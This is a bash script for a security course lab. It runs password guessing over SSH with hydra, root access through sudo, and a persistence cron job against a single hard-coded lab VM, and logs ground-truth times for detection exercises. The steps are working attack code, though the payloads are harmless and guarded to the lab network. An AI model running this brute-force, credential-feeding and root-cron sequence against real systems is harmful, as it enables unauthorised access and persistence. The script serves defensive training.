#!/usr/bin/env bash
# CNC 411 lab - the Linux attack story. Run on the Kali VM only.
# Usage: bash linux.sh 5     records RUN-2026-005, 006 and 007
#   1. Password guessing over SSH      T1110.001
#   2. Root rights with sudo           T1548.003
#   3. A cron job that stays behind    T1053.003 (harmless: it writes one log line)
set -euo pipefail

TARGET="192.168.88.20"      # hard-coded: linux01 is the only allowed target
VICTIM="webadmin"           # synthetic account made by setup-linux01.sh
FIRST="${1:?Give the first run number, for example 5}"
[[ "$FIRST" =~ ^[0-9]{1,3}$ ]] || { echo "The run number must be a number, like 5." >&2; exit 1; }
FIRST=$((10#$FIRST))

ROUTE="$(ip -4 route get "$TARGET")"
# Only two ways are allowed: directly, or through the lab firewall.
if [[ "$ROUTE" == *" via "* && "$ROUTE" != *" via 192.168.116.5 "* ]]; then
    echo "linux01 is not on this VM's local lab network. Stopping." >&2
    exit 1
fi
SOURCE_IP="$(sed -n 's/.* src \([0-9.]*\).*/\1/p' <<< "$ROUTE")"

OUT="$HOME/lab-runs"
mkdir -p "$OUT"
TRUTH="$OUT/ground_truth.csv"
[[ -f "$TRUTH" ]] || echo "exercise_run_id,mitre_technique_id,source_ip,target,start_utc,end_utc" > "$TRUTH"
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT
now() { date -u +%Y-%m-%dT%H:%M:%SZ; }
record() {   # number, technique, start
    local run end
    run="$(printf 'RUN-2026-%03d' "$1")"; end="$(now)"
    echo "$run,$2,$SOURCE_IP,$TARGET,$3,$end" >> "$TRUTH"
    echo "[$run] $2 done, $3 to $end"
}

echo "== 1. Guessing the password of $VICTIM"
printf '%s\n' password 123456 admin webadmin letmein qwerty welcome1 Passw0rd admin123 \
    changeme Winter2025 Spring2026 CHANGE-ME-linux > "$WORK/words"
START="$(now)"
timeout 120 hydra -l "$VICTIM" -P "$WORK/words" -t 4 -f -o "$WORK/found" "ssh://$TARGET" || true
FOUND="$(sed -n 's/.*password: //p' "$WORK/found" 2>/dev/null | head -1)"
if [[ -z "$FOUND" ]]; then echo "The password was not found. Nothing was recorded." >&2; exit 1; fi
record "$FIRST" T1110.001 "$START"
sleep 5

# ssh asks this small helper for the password instead of the keyboard.
printf '#!/bin/sh\nprintf "%%s\\n" "$LAB_FOUND"\n' > "$WORK/ask"
chmod 700 "$WORK/ask"
as_victim() {
    printf '%s\n' "$FOUND" | LAB_FOUND="$FOUND" SSH_ASKPASS="$WORK/ask" SSH_ASKPASS_REQUIRE=force \
        ssh -o StrictHostKeyChecking=accept-new -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 \
        -o ConnectTimeout=10 "$VICTIM@$TARGET" "$1"
}

echo "== 2. Becoming root"
START="$(now)"
as_victim "sudo -S -p '' id"
record $((FIRST + 1)) T1548.003 "$START"
sleep 5

echo "== 3. Leaving a cron job behind"
START="$(now)"
as_victim "sudo -S -p '' sh -c 'echo \"*/30 * * * * root /usr/bin/logger lab-persistence-test\" > /etc/cron.d/lab-persistence'"
record $((FIRST + 2)) T1053.003 "$START"
echo "Finished. Ground truth saved in $TRUTH"
